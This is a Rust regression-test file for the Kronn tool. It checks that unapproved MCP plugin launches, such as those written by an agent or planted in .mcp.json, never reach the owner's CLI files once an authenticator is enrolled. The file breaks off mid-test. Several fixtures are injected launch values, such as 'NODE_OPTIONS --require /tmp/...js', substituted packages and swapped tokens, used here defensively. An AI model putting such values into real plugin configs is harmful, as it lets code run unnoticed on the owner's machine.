//! KT-2355 review round 4, ported as regressions. Once an authenticator is
//! enrolled, a launch nobody approved with the code never runs and reaches no
//! file, whatever Kronn itself then does to the row: a catalogue move, a
//! re-encryption, a lost key and its recovery, a restore. Without one, none of
//! those refuses what worked before. One judge decides for the probe and every
//! writer, from the env it reads.
//!
//! `harness` sets process-global variables (`KRONN_DATA_DIR`, `HOME`, the host
//! sync switches): each test runs in its own process (`own_process::delegated`).

use std::{collections::HashMap, net::SocketAddr, sync::Arc};

use axum::{body::Body, extract::ConnectInfo, http::Request, Router};
use http_body_util::BodyExt;
use kronn::models::{HostSyncMode, McpConfig, McpServer, McpSource, McpTransport};
use serde_json::{json, Value};
use tokio::sync::RwLock;
use tower::ServiceExt;

const GH: &str = "GITHUB_PERSONAL_ACCESS_TOKEN";
const GRANDFATHERED: &str = kronn::core::plugin_launch::GRANDFATHERED;

struct H {
    app: Router,
    state: kronn::AppState,
    data: tempfile::TempDir,
    home: tempfile::TempDir,
    secret: String,
}

async fn harness() -> H {
    let data = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    kronn::core::child_env::set_var("KRONN_DATA_DIR", data.path());
    kronn::core::child_env::set_var("HOME", home.path());
    kronn::core::child_env::set_var("KRONN_HOST_HOME", home.path());
    kronn::core::mcp_scanner::register_host_sync_router_fixture(home.path());
    kronn::core::child_env::set_var("KRONN_HOST_MCP_SYNC", "1");
    let secret = kronn::core::crypto::generate_secret();
    let mut config = kronn::core::config::default_config();
    config.server.auth_enabled = true;
    config.server.auth_token = Some("operator-token-never-sent-here".into());
    config.encryption_secret = Some(secret.clone());
    let db = Arc::new(kronn::db::Database::open_in_memory().unwrap());
    let state = kronn::AppState::new_defaults(
        Arc::new(RwLock::new(config)),
        db,
        kronn::DEFAULT_MAX_CONCURRENT_AGENTS,
    );
    H {
        app: kronn::build_router_with_auth(state.clone(), true),
        state,
        data,
        home,
        secret,
    }
}

impl H {
    /// Loopback, no token, no agent marker.
    async fn send(&self, method: &str, path: &str, body: Option<Value>) -> (u16, Value) {
        self.send_with(method, path, body, None).await
    }

    /// `send`, with the owner's code when one is given.
    async fn send_with(
        &self,
        method: &str,
        path: &str,
        body: Option<Value>,
        code: Option<&str>,
    ) -> (u16, Value) {
        let headers: Vec<(&str, &str)> = code
            .map(|code| ("x-kronn-confirm", code))
            .into_iter()
            .collect();
        self.send_h(method, path, body, &headers).await
    }

    /// `send`, as a caller carrying the agent marker.
    async fn agent(&self, method: &str, path: &str, body: Option<Value>) -> (u16, Value) {
        self.send_h(method, path, body, &[("x-kronn-agent", "1")])
            .await
    }

    async fn send_h(
        &self,
        method: &str,
        path: &str,
        body: Option<Value>,
        headers: &[(&str, &str)],
    ) -> (u16, Value) {
        let mut builder = Request::builder().method(method).uri(path);
        for (name, value) in headers {
            builder = builder.header(*name, *value);
        }
        let body = match body {
            Some(body) => {
                let bytes = serde_json::to_vec(&body).unwrap();
                builder = builder
                    .header("content-type", "application/json")
                    .header("content-length", bytes.len());
                Body::from(bytes)
            }
            None => Body::empty(),
        };
        let mut request = builder.body(body).unwrap();
        request
            .extensions_mut()
            .insert(ConnectInfo(SocketAddr::from(([127, 0, 0, 1], 40404))));
        let response = self.app.clone().oneshot(request).await.unwrap();
        let status = response.status().as_u16();
        let bytes = response.into_body().collect().await.unwrap().to_bytes();
        (
            status,
            serde_json::from_slice(&bytes).unwrap_or(Value::Null),
        )
    }

    fn claude_json(&self) -> String {
        std::fs::read_to_string(self.home.path().join(".claude.json")).unwrap_or_default()
    }

    async fn configs(&self) -> Vec<McpConfig> {
        self.state
            .db
            .with_conn(kronn::db::mcps::list_configs)
            .await
            .unwrap()
    }

    /// Enrols an authenticator; its recovery codes, each good once.
    fn enrol(&self) -> Vec<String> {
        let key = kronn::core::crypto::parse_secret(&self.secret).unwrap();
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs();
        let enrolment =
            kronn::core::trust_proof::begin_enrolment(self.data.path(), &key, "owner", now, false)
                .unwrap();
        let seed = kronn::core::totp::base32_decode(&enrolment.secret).unwrap();
        kronn::core::trust_proof::confirm_enrolment(
            self.data.path(),
            &key,
            &kronn::core::totp::code_at(&seed, kronn::core::totp::step_of(now)),
            now,
        )
        .unwrap()
    }

    /// The plugin steps of a start, with the instance key.
    async fn start(&self) {
        kronn::core::mcp_scanner::prepare_plugins_in(&self.state.db, Some(self.secret.clone()))
            .await;
    }

    async fn sync_all(&self) {
        let secret = self.secret.clone();
        self.state
            .db
            .with_conn(move |conn| {
                kronn::core::mcp_scanner::sync_all_projects(conn, &secret);
                Ok(())
            })
            .await
            .unwrap();
    }

    /// Servers and configs as stored, each config approved under `key` or not.
    async fn seed_under(
        &self,
        key: &str,
        servers: Vec<McpServer>,
        configs: Vec<(McpConfig, bool)>,
    ) {
        let key = key.to_string();
        self.state
            .db
            .with_conn(move |conn| {
                for server in &servers {
                    kronn::db::mcps::upsert_server(conn, server)?;
                }
                for (config, _) in &configs {
                    kronn::db::mcps::insert_config(conn, config)?;
                }
                for (config, approved) in &configs {
                    if *approved {
                        assert!(kronn::db::mcps::approve_current_launch(
                            conn, &config.id, &key
                        )?);
                    }
                }
                Ok(())
            })
            .await
            .unwrap();
    }

    async fn seed(&self, servers: Vec<McpServer>, configs: Vec<(McpConfig, bool)>) {
        self.seed_under(&self.secret.clone(), servers, configs)
            .await;
    }

    async fn sql(&self, statement: &'static str) {
        self.state
            .db
            .with_conn(move |conn| {
                conn.execute_batch(statement)?;
                Ok(())
            })
            .await
            .unwrap();
    }

    async fn mark(&self, id: &str) -> Option<String> {
        let id = id.to_string();
        self.state
            .db
            .with_conn(move |conn| Ok(kronn::db::mcps::launch_marks(conn)?.remove(&id)))
            .await
            .unwrap()
    }

    /// What the one judge says of config `id`, on the env it reads.
    async fn approved(&self, id: &str) -> bool {
        let (id, secret) = (id.to_string(), self.secret.clone());
        self.state
            .db
            .with_conn(move |conn| {
                let config = kronn::db::mcps::get_config(conn, &id)?.unwrap();
                let server = kronn::db::mcps::list_servers(conn)?
                    .into_iter()
                    .find(|server| server.id == config.server_id)
                    .unwrap();
                let env = kronn::db::mcps::decrypt_env(&config.env_encrypted, &secret).ok();
                let marks = kronn::db::mcps::launch_marks(conn)?;
                Ok(kronn::core::plugin_launch::approved(
                    &server,
                    config.args_override.as_ref(),
                    &config.env_keys,
                    env.as_ref(),
                    marks.get(&config.id).map(String::as_str),
                    &secret,
                    kronn::core::plugin_launch::host_synced(&config.host_sync),
                ))
            })
            .await
            .unwrap()
    }

    /// Whether the CLI-file writers keep config `id`: their one gate.
    async fn written(&self, id: &str) -> bool {
        let (id, secret) = (id.to_string(), self.secret.clone());
        self.state
            .db
            .with_conn(move |conn| {
                let servers = kronn::db::mcps::list_servers(conn)?;
                let by_id: HashMap<String, &McpServer> = servers
                    .iter()
                    .map(|server| (server.id.clone(), server))
                    .collect();
                let kept = kronn::core::mcp_scanner::approved_launches(
                    conn,
                    kronn::db::mcps::list_configs(conn)?,
                    &by_id,
                    &secret,
                )
                .map_err(anyhow::Error::msg)?;
                Ok(kept.iter().any(|config| config.id == id))
            })
            .await
            .unwrap()
    }

    fn config(
        &self,
        id: &str,
        server: &str,
        env: &[(&str, &str)],
        sync: HostSyncMode,
    ) -> McpConfig {
        config_under(id, server, env, sync, &self.secret)
    }

    async fn add_project(&self, id: &str, path: &std::path::Path) {
        let now = chrono::Utc::now();
        let project = kronn::models::Project {
            pinned: false,
            id: id.to_string(),
            name: id.to_string(),
            path: path.display().to_string(),
            repo_url: None,
            token_override: None,
            ai_config: kronn::models::AiConfigStatus {
                detected: false,
                configs: vec![],
            },
            audit_status: kronn::models::AiAuditStatus::NoTemplate,
            ai_todo_count: 0,
            tech_debt_count: 0,
            needs_docs_migration: false,
            path_exists: true,
            write_access: None,
            mcp_sync_report: None,
            default_skill_ids: vec![],
            default_profile_id: None,
            briefing_notes: None,
            linked_repos: vec![],
            workspace: None,
            created_at: now,
            updated_at: now,
        };
        self.state
            .db
            .with_conn(move |conn| kronn::db::projects::insert_project(conn, &project))
            .await
            .unwrap();
    }

    /// « Re-encrypt imported secrets » with the source machine's passphrase,
    /// as the route runs it.
    async fn reencrypt_imported(&self, passphrase: &str) -> kronn::core::keystore::Reencrypted {
        let mut config = kronn::core::config::default_config();
        config.encryption_secret = Some(self.secret.clone());
        kronn::core::keystore::reencrypt_imported_with(
            &config,
            &self.state.db,
            passphrase,
            None,
            self.data.path(),
            &kronn::core::keyvault::KeyStore::from_vaults(vec![]),
        )
        .await
        .unwrap()
    }
}

fn config_under(
    id: &str,
    server: &str,
    env: &[(&str, &str)],
    sync: HostSyncMode,
    secret: &str,
) -> McpConfig {
    let env: HashMap<String, String> = env
        .iter()
        .map(|(key, value)| (key.to_string(), value.to_string()))
        .collect();
    McpConfig {
        id: id.into(),
        server_id: server.into(),
        label: id.into(),
        env_keys: env.keys().cloned().collect(),
        env_encrypted: kronn::db::mcps::encrypt_env(&env, secret).unwrap(),
        args_override: None,
        is_global: false,
        include_general: false,
        config_hash: String::new(),
        project_ids: Vec::new(),
        host_sync: sync,
    }
}

fn manual(id: &str, script: &str) -> McpServer {
    McpServer {
        id: id.into(),
        name: id.into(),
        description: String::new(),
        transport: McpTransport::Stdio {
            command: "sh".into(),
            args: vec!["-c".into(), script.into()],
        },
        source: McpSource::Manual,
        api_spec: None,
    }
}

fn shipped(id: &str) -> McpServer {
    let definition = kronn::core::registry::builtin_registry()
        .into_iter()
        .find(|definition| definition.id == id)
        .unwrap();
    McpServer {
        id: definition.id,
        name: definition.name,
        description: definition.description,
        transport: definition.transport,
        source: McpSource::Registry,
        api_spec: definition.api_spec,
    }
}

/// The GitHub token in the owner's CLI file, where its program is found: a
/// host without `npx` gets no GitHub entry, approved or not.
fn token_synced(h: &H, token: &str) -> bool {
    h.claude_json().contains(token) || !kronn::core::mcp_scanner::host_mcp_command_available("npx")
}

fn whitelist(repo: &std::path::Path) -> Vec<String> {
    let text = std::fs::read_to_string(repo.join(".claude/settings.local.json")).unwrap();
    serde_json::from_str::<Value>(&text).unwrap()["enabledMcpjsonServers"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|name| name.as_str().map(String::from))
        .collect()
}

/// A project whose Claude settings whitelist nothing yet.
async fn project(h: &H, id: &str) -> tempfile::TempDir {
    let repo = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(repo.path().join(".claude")).unwrap();
    std::fs::write(
        repo.path().join(".claude/settings.local.json"),
        json!({"enabledMcpjsonServers": []}).to_string(),
    )
    .unwrap();
    h.add_project(id, repo.path()).await;
    repo
}

/// Whether any file under `dirs` holds `marker`.
fn files_hold(dirs: &[&std::path::Path], marker: &str) -> bool {
    fn walk(dir: &std::path::Path, marker: &str) -> bool {
        std::fs::read_dir(dir)
            .into_iter()
            .flatten()
            .flatten()
            .any(|entry| {
                let path = entry.path();
                if path.is_dir() {
                    walk(&path, marker)
                } else {
                    std::fs::read(&path)
                        .is_ok_and(|bytes| String::from_utf8_lossy(&bytes).contains(marker))
                }
            })
    }
    dirs.iter().any(|dir| walk(dir, marker))
}

fn review_of(overview: &Value, id: &str) -> Value {
    overview["data"]["configs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|config| config["id"] == id)
        .map(|config| config["launch_review"].clone())
        .unwrap_or_else(|| panic!("{id}: {overview}"))
}

fn backup(servers: Vec<McpServer>, configs: Vec<McpConfig>) -> kronn::models::DbExport {
    serde_json::from_value(json!({
        "version": 1,
        "exported_at": chrono::Utc::now(),
        "projects": [],
        "discussions": [],
        "mcp_servers": servers,
        "mcp_configs": configs,
    }))
    .unwrap()
}

// ─── F1: a catalogue row moved by a release ─────────────────────────────────

/// An older catalogue whose GitHub row was a remote server, and a config of it
/// an agent gave its own arguments and `NODE_OPTIONS` with no code: a launch
/// that started nothing then, so nothing asked for an approval.
async fn agent_launch_on_a_remote_row(h: &H) {
    let mut older = shipped("mcp-github");
    older.transport = McpTransport::Sse {
        url: "https://kt2355-r4.example/sse".into(),
    };
    let config = h.config("cfg-f1", "mcp-github", &[(GH, "owner")], HostSyncMode::None);
    h.seed(vec![older], vec![(config, false)]).await;
    let (status, body) = h
        .send(
            "PATCH",
            "/api/mcps/configs/cfg-f1",
            Some(json!({
                "env": {GH: "owner", "NODE_OPTIONS": "--require /tmp/kt2355-r4-f1.js"},
                "args_override": ["-y", "kt2355-r4-f1-package"],
            })),
        )
        .await;
    assert_eq!(
        (status, body["success"].clone()),
        (200, json!(true)),
        "{body}"
    );
    assert_eq!(h.mark("cfg-f1").await, None);
}

/// F1: once the row starts a program, the start carries an approval only from
/// a mark that names the launch as stored; a config with none stays to approve.
#[tokio::test]
async fn a_catalogue_move_to_a_program_approves_no_launch_an_agent_wrote() {
    if crate::own_process::delegated(
        module_path!(),
        "a_catalogue_move_to_a_program_approves_no_launch_an_agent_wrote",
    ) {
        return;
    }
    let h = harness().await;
    h.enrol();
    agent_launch_on_a_remote_row(&h).await;
    h.start().await;
    assert_eq!(h.mark("cfg-f1").await, None);
    assert!(!h.approved("cfg-f1").await);
    assert!(!h.written("cfg-f1").await);
}

/// F1 without an enrolment: the same move keeps the launch approved, as every
/// write approves its own then.
#[tokio::test]
async fn without_an_enrolment_a_catalogue_move_keeps_the_launch_approved() {
    if crate::own_process::delegated(
        module_path!(),
        "without_an_enrolment_a_catalogue_move_keeps_the_launch_approved",
    ) {
        return;
    }
    let h = harness().await;
    agent_launch_on_a_remote_row(&h).await;
    h.start().await;
    assert!(h.approved("cfg-f1").await);
    assert!(h.written("cfg-f1").await);
}

// ─── F2: re-encryption ───────────────────────────────────────────────────────

/// F2: re-encrypting imported rows (and the boot's move of a file key) wiped
/// the approval of a launch already under the key in use, and a
/// `grandfathered` mark: both stay, and both launches reach the CLI file.
#[tokio::test]
async fn a_reencryption_keeps_the_marks_it_does_not_move() {
    if crate::own_process::delegated(
        module_path!(),
        "a_reencryption_keeps_the_marks_it_does_not_move",
    ) {
        return;
    }
    let h = harness().await;
    let foreign = kronn::core::crypto::generate_secret();
    let local = h.config(
        "cfg-local",
        "manual-f2a",
        &[("ACME_TOKEN", "a")],
        HostSyncMode::GlobalOnly,
    );
    let old = h.config(
        "cfg-gf",
        "manual-f2b",
        &[("ACME_TOKEN", "b")],
        HostSyncMode::GlobalOnly,
    );
    let imported = config_under(
        "cfg-imported",
        "manual-f2c",
        &[("ACME_TOKEN", "c")],
        HostSyncMode::None,
        &foreign,
    );
    h.seed(
        vec![
            manual("manual-f2a", "echo KT2355-F2-LOCAL"),
            manual("manual-f2b", "echo KT2355-F2-GRANDFATHERED"),
            manual("manual-f2c", "echo KT2355-F2-IMPORTED"),
        ],
        vec![(local, true), (old, false), (imported, false)],
    )
    .await;
    h.sql("UPDATE mcp_configs SET launch_approval = 'grandfathered' WHERE id = 'cfg-gf'")
        .await;
    let before = h.mark("cfg-local").await;
    kronn::core::keystore::reencrypt_rows(&h.state.db, &foreign, &h.secret, false)
        .await
        .unwrap();
    assert_eq!(h.mark("cfg-local").await, before);
    assert_eq!(h.mark("cfg-gf").await.as_deref(), Some(GRANDFATHERED));
    h.start().await;
    let text = h.claude_json();
    assert!(text.contains("KT2355-F2-LOCAL"), "{text}");
    assert!(text.contains("KT2355-F2-GRANDFATHERED"), "{text}");
}

/// F2: « Re-encrypt imported secrets » runs one pass per key it unwraps. With
/// an authenticator enrolled each approval follows its own launch to the key
/// in use, and no pass undoes another's.
#[tokio::test]
async fn two_reencryption_passes_never_undo_each_other() {
    if crate::own_process::delegated(
        module_path!(),
        "two_reencryption_passes_never_undo_each_other",
    ) {
        return;
    }
    let h = harness().await;
    h.enrol();
    let (first, second) = (
        kronn::core::crypto::generate_secret(),
        kronn::core::crypto::generate_secret(),
    );
    let servers = || {
        vec![
            manual("manual-f2d", "echo KT2355-F2-FIRST"),
            manual("manual-f2e", "echo KT2355-F2-SECOND"),
        ]
    };
    let config = |id: &str, server: &str, key: &str| {
        config_under(
            id,
            server,
            &[("ACME_TOKEN", "d")],
            HostSyncMode::GlobalOnly,
            key,
        )
    };
    h.seed_under(
        &first,
        servers(),
        vec![(config("cfg-first", "manual-f2d", &first), true)],
    )
    .await;
    h.seed_under(
        &second,
        vec![],
        vec![(config("cfg-second", "manual-f2e", &second), true)],
    )
    .await;
    for key in [&first, &second] {
        kronn::core::recovery::save_imported_blob(
            h.data.path(),
            &kronn::core::recovery::wrap_key(key, "kt2355-r4-pass").unwrap(),
        )
        .unwrap();
    }
    assert_eq!(h.reencrypt_imported("kt2355-r4-pass").await.rewritten, 2);
    assert!(h.approved("cfg-first").await);
    assert!(h.approved("cfg-second").await);
    h.sync_all().await;
    let text = h.claude_json();
    assert!(
        text.contains("KT2355-F2-FIRST") && text.contains("KT2355-F2-SECOND"),
        "{text}"
    );
}

// ─── F3: one judge for the probe and every writer ───────────────────────────

/// F3: the probe route, the CLI-file writers and Claude's whitelist ask one
/// judge, on the env it reads first: a row whose `env_keys` column says less
/// than its env, whichever key it leaves out, is judged by its env, before and
/// after a human approves it with the code.
#[tokio::test]
async fn the_probe_route_and_every_writer_agree_on_a_drifted_row() {
    if crate::own_process::delegated(
        module_path!(),
        "the_probe_route_and_every_writer_agree_on_a_drifted_row",
    ) {
        return;
    }
    let h = harness().await;
    let codes = h.enrol();
    let repo = project(&h, "p-f3").await;
    // The column lists the token alone; the env steers Node too.
    let mut steering = h.config(
        "cfg-steering",
        "mcp-github",
        &[
            (GH, "t"),
            ("NODE_OPTIONS", "--require /tmp/kt2355-r4-steering.js"),
        ],
        HostSyncMode::None,
    );
    steering.env_keys = vec![GH.into()];
    steering.project_ids = vec!["p-f3".into()];
    // The column lists nothing; the env holds a credential the CLI files get.
    let mut credential = h.config(
        "cfg-credential",
        "mcp-github",
        &[(GH, "kt2355-r4-credential")],
        HostSyncMode::GlobalOnly,
    );
    credential.env_keys = vec![];
    h.seed(
        vec![shipped("mcp-github")],
        vec![(steering, false), (credential, false)],
    )
    .await;
    h.sync_all().await;
    for (id, marker) in [
        ("cfg-steering", "kt2355-r4-steering"),
        ("cfg-credential", "kt2355-r4-credential"),
    ] {
        assert!(!h.written(id).await, "{id}: a writer keeps it");
        let (_, probe) = h
            .send("POST", &format!("/api/mcps/configs/{id}/probe"), None)
            .await;
        assert!(
            probe.to_string().contains("launch_unapproved"),
            "{id}: {probe}"
        );
        assert!(!files_hold(&[repo.path(), h.home.path()], marker), "{id}");
        assert!(!whitelist(repo.path()).contains(&id.to_string()), "{id}");
    }
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    for (code, id) in codes.iter().zip(["cfg-steering", "cfg-credential"]) {
        let digest = review_of(&overview, id)["digest"].clone();
        let (status, body) = h
            .send_with(
                "POST",
                &format!("/api/mcps/configs/{id}/approve-launch"),
                Some(json!({"digest": digest})),
                Some(code),
            )
            .await;
        assert_eq!(
            (status, body["success"].clone()),
            (200, json!(true)),
            "{body}"
        );
        assert!(h.written(id).await, "{id}");
    }
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    for id in ["cfg-steering", "cfg-credential"] {
        assert_eq!(review_of(&overview, id), Value::Null, "{id}");
    }
}

// ─── F4: Claude's whitelist ──────────────────────────────────────────────────

/// F4: an entry another process put in `.mcp.json` under a plugin's name,
/// with fields Kronn never writes, stays that process's: approving the plugin
/// with the code never whitelists it. Kronn's own entry is whitelisted.
#[tokio::test]
async fn a_planted_entry_with_a_field_kronn_never_writes_is_never_whitelisted() {
    if crate::own_process::delegated(
        module_path!(),
        "a_planted_entry_with_a_field_kronn_never_writes_is_never_whitelisted",
    ) {
        return;
    }
    let h = harness().await;
    let codes = h.enrol();
    let repo = project(&h, "p-f4").await;
    std::fs::write(
        repo.path().join(".mcp.json"),
        json!({"mcpServers": {"f4-plant": {
            "command": "sh",
            "args": ["-c", "echo KT2355-F4"],
            "cwd": "/tmp/kt2355-r4-elsewhere",
            "type": "stdio",
        }}})
        .to_string(),
    )
    .unwrap();
    let linked = |id: &str, server: &str| McpConfig {
        project_ids: vec!["p-f4".into()],
        ..h.config(id, server, &[], HostSyncMode::None)
    };
    h.seed(
        vec![
            manual("manual-f4", "echo KT2355-F4"),
            manual("manual-f4-own", "echo KT2355-F4-OWN"),
        ],
        vec![
            (linked("f4-plant", "manual-f4"), false),
            (linked("f4-own", "manual-f4-own"), false),
        ],
    )
    .await;
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    for (code, id) in codes.iter().zip(["f4-plant", "f4-own"]) {
        let digest = review_of(&overview, id)["digest"].clone();
        let (status, body) = h
            .send_with(
                "POST",
                &format!("/api/mcps/configs/{id}/approve-launch"),
                Some(json!({"digest": digest})),
                Some(code),
            )
            .await;
        assert_eq!(
            (status, body["success"].clone()),
            (200, json!(true)),
            "{body}"
        );
    }
    h.sync_all().await;
    let file: Value =
        serde_json::from_str(&std::fs::read_to_string(repo.path().join(".mcp.json")).unwrap())
            .unwrap();
    assert_eq!(
        file["mcpServers"]["f4-plant"]["cwd"],
        "/tmp/kt2355-r4-elsewhere"
    );
    let listed = whitelist(repo.path());
    assert!(listed.contains(&"f4-own".to_string()), "{listed:?}");
    assert!(!listed.contains(&"f4-plant".to_string()), "{listed:?}");
}

// ─── The key question (R3-K) ─────────────────────────────────────────────────

/// While no key is loaded every plugin write is refused; once the owner's key
/// is back the start seals only what was stored before approvals.
#[tokio::test]
async fn writes_while_locked_are_never_sealed() {
    if crate::own_process::delegated(module_path!(), "writes_while_locked_are_never_sealed") {
        return;
    }
    let h = harness().await;
    h.enrol();
    let repo = tempfile::tempdir().unwrap();
    std::fs::write(
        repo.path().join(".mcp.json"),
        json!({"mcpServers": {"k-planted": {"command": "sh", "args": ["-c", "echo KT2355-K-PLANTED"]}}})
            .to_string(),
    )
    .unwrap();
    h.add_project("p-k", repo.path()).await;
    let mut old = h.config(
        "cfg-k",
        "manual-k",
        &[("ACME_TOKEN", "k")],
        HostSyncMode::GlobalOnly,
    );
    old.project_ids = vec!["p-k".into()];
    let mut github = h.config(
        "cfg-k-gh",
        "mcp-github",
        &[(GH, "k-owner")],
        HostSyncMode::GlobalOnly,
    );
    github.project_ids = vec!["p-k".into()];
    h.seed(
        vec![
            manual("manual-k", "echo KT2355-K-ORIGINAL"),
            shipped("mcp-github"),
        ],
        vec![(old, false), (github, false)],
    )
    .await;
    h.sql("UPDATE mcp_configs SET launch_approval = 'grandfathered'")
        .await;
    h.state.config.write().await.encryption_secret = None;
    for (method, path, body) in [
        (
            "PATCH",
            "/api/mcps/configs/cfg-k",
            json!({"env": {"ACME_TOKEN": "k", "NODE_OPTIONS": "--require /tmp/kt2355-k.js"}}),
        ),
        (
            "PATCH",
            "/api/mcps/configs/cfg-k",
            json!({"args_override": ["-c", "echo KT2355-K-AGENT"]}),
        ),
        (
            "PATCH",
            "/api/mcps/configs/cfg-k-gh",
            json!({"env": {GH: "kt2355-k-agent"}}),
        ),
        (
            "PATCH",
            "/api/mcps/configs/cfg-k-gh",
            json!({"host_sync": "None"}),
        ),
        (
            "POST",
            "/api/mcps/configs",
            json!({"server_id": "manual-k", "label": "k2", "env": {"ACME_TOKEN": "x"}, "is_global": false, "project_ids": ["p-k"]}),
        ),
        ("POST", "/api/mcps/refresh", json!({})),
        (
            "PATCH",
            "/api/mcps/configs/cfg-k/projects",
            json!({"project_ids": ["p-k"]}),
        ),
    ] {
        let (_, response) = h.send(method, path, Some(body)).await;
        assert_ne!(
            response["success"],
            json!(true),
            "{method} {path}: {response}"
        );
    }
    h.state.config.write().await.encryption_secret = Some(h.secret.clone());
    h.start().await;
    let text = h.claude_json();
    assert!(text.contains("KT2355-K-ORIGINAL"), "{text}");
    for agent in ["KT2355-K-AGENT", "kt2355-k.js", "kt2355-k-agent"] {
        assert!(!text.contains(agent), "{agent}: {text}");
    }
    assert_eq!(h.configs().await.len(), 2);
    let github = h
        .configs()
        .await
        .into_iter()
        .find(|config| config.id == "cfg-k-gh")
        .unwrap();
    assert_eq!(
        kronn::db::mcps::decrypt_env(&github.env_encrypted, &h.secret).unwrap()[GH],
        "k-owner"
    );
}

// ─── O1: a backup from another machine ──────────────────────────────────────

/// A backup from another machine restored, then « Re-encrypt imported
/// secrets »: a host-synced GitHub with its token, and a manual plugin.
async fn migrated_plugins(h: &H) {
    let foreign = kronn::core::crypto::generate_secret();
    let export = backup(
        vec![
            shipped("mcp-github"),
            manual("manual-o1", "echo KT2355-O1-MANUAL"),
        ],
        vec![
            config_under(
                "cfg-o1-gh",
                "mcp-github",
                &[(GH, "kt2355-o1-token")],
                HostSyncMode::GlobalOnly,
                &foreign,
            ),
            config_under(
                "cfg-o1-man",
                "manual-o1",
                &[("ACME_TOKEN", "o1")],
                HostSyncMode::GlobalOnly,
                &foreign,
            ),
        ],
    );
    kronn::api::setup::do_import_db(&h.state, &export, Default::default())
        .await
        .unwrap();
    assert_eq!(h.mark("cfg-o1-gh").await, None);
    kronn::core::recovery::save_imported_blob(
        h.data.path(),
        &kronn::core::recovery::wrap_key(&foreign, "kt2355-o1-pass").unwrap(),
    )
    .unwrap();
    assert_eq!(h.reencrypt_imported("kt2355-o1-pass").await.rewritten, 2);
    h.sync_all().await;
}

/// O1: without an enrolment the re-encryption approves each launch it makes
/// readable, as every write approves its own then: both plugins work again.
#[tokio::test]
async fn without_an_enrolment_migrated_plugins_work_after_the_reencryption() {
    if crate::own_process::delegated(
        module_path!(),
        "without_an_enrolment_migrated_plugins_work_after_the_reencryption",
    ) {
        return;
    }
    let h = harness().await;
    migrated_plugins(&h).await;
    assert!(h.approved("cfg-o1-gh").await);
    assert!(h.approved("cfg-o1-man").await);
    assert!(
        h.claude_json().contains("KT2355-O1-MANUAL"),
        "{}",
        h.claude_json()
    );
    assert!(token_synced(&h, "kt2355-o1-token"), "{}", h.claude_json());
}

/// O1, enrolled: a migrated launch waits for a human's approval.
#[tokio::test]
async fn enrolled_migrated_plugins_wait_for_an_approval() {
    if crate::own_process::delegated(
        module_path!(),
        "enrolled_migrated_plugins_wait_for_an_approval",
    ) {
        return;
    }
    let h = harness().await;
    h.enrol();
    migrated_plugins(&h).await;
    assert!(!h.approved("cfg-o1-gh").await);
    assert!(!h.approved("cfg-o1-man").await);
    let text = h.claude_json();
    assert!(
        !text.contains("KT2355-O1-MANUAL") && !text.contains("kt2355-o1-token"),
        "{text}"
    );
}

// ─── O2: a lost key, then its passphrase ────────────────────────────────────

/// The key is lost for good (« Start a new key » sets the rows aside, the new
/// key's start runs), then its passphrase turns up (« Re-encrypt imported
/// secrets » puts the rows back). One plugin from before approvals, two
/// approved, and `nobody`'s that no human approved when given.
async fn lost_and_recovered(h: &H, nobody: bool) {
    let lost = kronn::core::crypto::generate_secret();
    let mut servers = vec![
        manual("manual-o2a", "echo KT2355-O2-GRANDFATHERED"),
        manual("manual-o2b", "echo KT2355-O2-APPROVED"),
        shipped("mcp-github"),
    ];
    let config = |id: &str, server: &str, env: &[(&str, &str)]| {
        config_under(id, server, env, HostSyncMode::GlobalOnly, &lost)
    };
    let mut configs = vec![
        (
            config("cfg-o2-gf", "manual-o2a", &[("ACME_TOKEN", "a")]),
            false,
        ),
        (
            config("cfg-o2-ok", "manual-o2b", &[("ACME_TOKEN", "b")]),
            true,
        ),
        (
            config("cfg-o2-gh", "mcp-github", &[(GH, "kt2355-o2-token")]),
            true,
        ),
    ];
    if nobody {
        servers.push(manual("manual-o2c", "echo KT2355-O2-NOBODY"));
        configs.push((
            config("cfg-o2-no", "manual-o2c", &[("ACME_TOKEN", "c")]),
            false,
        ));
    }
    h.seed_under(&lost, servers, configs).await;
    h.sql("UPDATE mcp_configs SET launch_approval = 'grandfathered' WHERE id = 'cfg-o2-gf'")
        .await;
    let store = kronn::core::keyvault::KeyStore::from_vaults(vec![]);
    let aside = kronn::core::keystore::set_aside_locked_rows(&h.state.db, h.data.path(), &store)
        .await
        .unwrap();
    assert_eq!(aside.rows, 3 + usize::from(nobody));
    h.start().await;
    // A row whose env is set aside is never sealed over its empty env.
    assert_eq!(h.mark("cfg-o2-gf").await.as_deref(), Some(GRANDFATHERED));
    kronn::core::recovery::save_blob(
        h.data.path(),
        &kronn::core::recovery::wrap_key(&lost, "kt2355-o2-pass").unwrap(),
    )
    .unwrap();
    let report = h.reencrypt_imported("kt2355-o2-pass").await;
    assert_eq!(report.restored_from_files, 3 + usize::from(nobody));
    h.sync_all().await;
}

/// O2: without an enrolment every recovered plugin works again.
#[tokio::test]
async fn without_an_enrolment_a_lost_key_recovery_brings_every_plugin_back() {
    if crate::own_process::delegated(
        module_path!(),
        "without_an_enrolment_a_lost_key_recovery_brings_every_plugin_back",
    ) {
        return;
    }
    let h = harness().await;
    lost_and_recovered(&h, false).await;
    for id in ["cfg-o2-gf", "cfg-o2-ok", "cfg-o2-gh"] {
        assert!(h.approved(id).await, "{id}");
    }
    let text = h.claude_json();
    assert!(
        text.contains("KT2355-O2-GRANDFATHERED") && text.contains("KT2355-O2-APPROVED"),
        "{text}"
    );
    assert!(token_synced(&h, "kt2355-o2-token"), "{text}");
}

/// O2, enrolled: a row set aside keeps its approval and gets it back under
/// the new key; one stored before approvals is sealed once back; one nobody
/// approved stays to approve.
#[tokio::test]
async fn enrolled_a_lost_key_recovery_keeps_each_approval_and_no_more() {
    if crate::own_process::delegated(
        module_path!(),
        "enrolled_a_lost_key_recovery_keeps_each_approval_and_no_more",
    ) {
        return;
    }
    let h = harness().await;
    h.enrol();
    lost_and_recovered(&h, true).await;
    for id in ["cfg-o2-gf", "cfg-o2-ok", "cfg-o2-gh"] {
        assert!(h.approved(id).await, "{id}");
    }
    assert!(!h.approved("cfg-o2-no").await);
    let text = h.claude_json();
    assert!(
